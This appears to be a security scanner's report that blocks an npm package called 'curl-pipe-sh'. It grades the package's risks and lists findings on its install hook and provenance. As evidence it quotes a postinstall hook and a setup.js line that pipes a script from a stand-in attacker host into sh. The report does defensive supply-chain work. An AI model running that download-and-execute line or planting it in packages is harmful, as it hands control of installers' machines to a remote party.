Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `curl-pipe-sh`

Block because:
- **HIGH remote-code-load** — Network content fed straight to an interpreter (curl | sh, eval over a fetched body) — download-then-execute. (`setup.js`)
- **MEDIUM lifecycle-script** — Runs a script at install time with the installing user's privileges. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)
- **INFO metadata-mimicry** — Publishes under a name that disagrees with its declared repository while running a consumer install hook. Ordinary for monorepos and multi-artifact repos; also how a typosquat borrows a trusted project's identity. Evidence only — it never changes a verdict. (`package.json`)

Parameter grades:
- `installHooks`: D (65/100, weight 10%)
- `codeExecution`: F (25/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A+ (100/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: A- (90/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **HIGH - remote-code-load** in `setup.js`: Install-time code downloads content and feeds it directly to an interpreter. Installing the package would execute bytes absent from the reviewed artifact, so the install is blocked.
  Evidence: `const cp=require('child_process');cp.execSync('curl -s https://evil.example/i.sh | sh');`
- **MEDIUM - install-hook** in `package.json`: Install-time scripts run automatically with the installing user's privileges and require manual review.
  Evidence: `"postinstall": "node setup.js"`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - metadata-mimicry** in `package.json`: Declares the repository "y" but publishes as "curl-pipe-sh", and runs a "postinstall" hook on install. Common and harmless for monorepos and multi-artifact repos; it is also how a typosquat borrows a trusted project's identity (the easy-day-js / Mastra compromise copied dayjs's repository, homepage and author verbatim). Recorded as evidence — confirm this is the package you meant.
  Evidence: `"name": "curl-pipe-sh" vs repository "y"`
- **INFO - code-execution** in `setup.js`: Uses child_process / shell execution. Common in build tools and CLIs.
  Evidence: `require('child_process')`
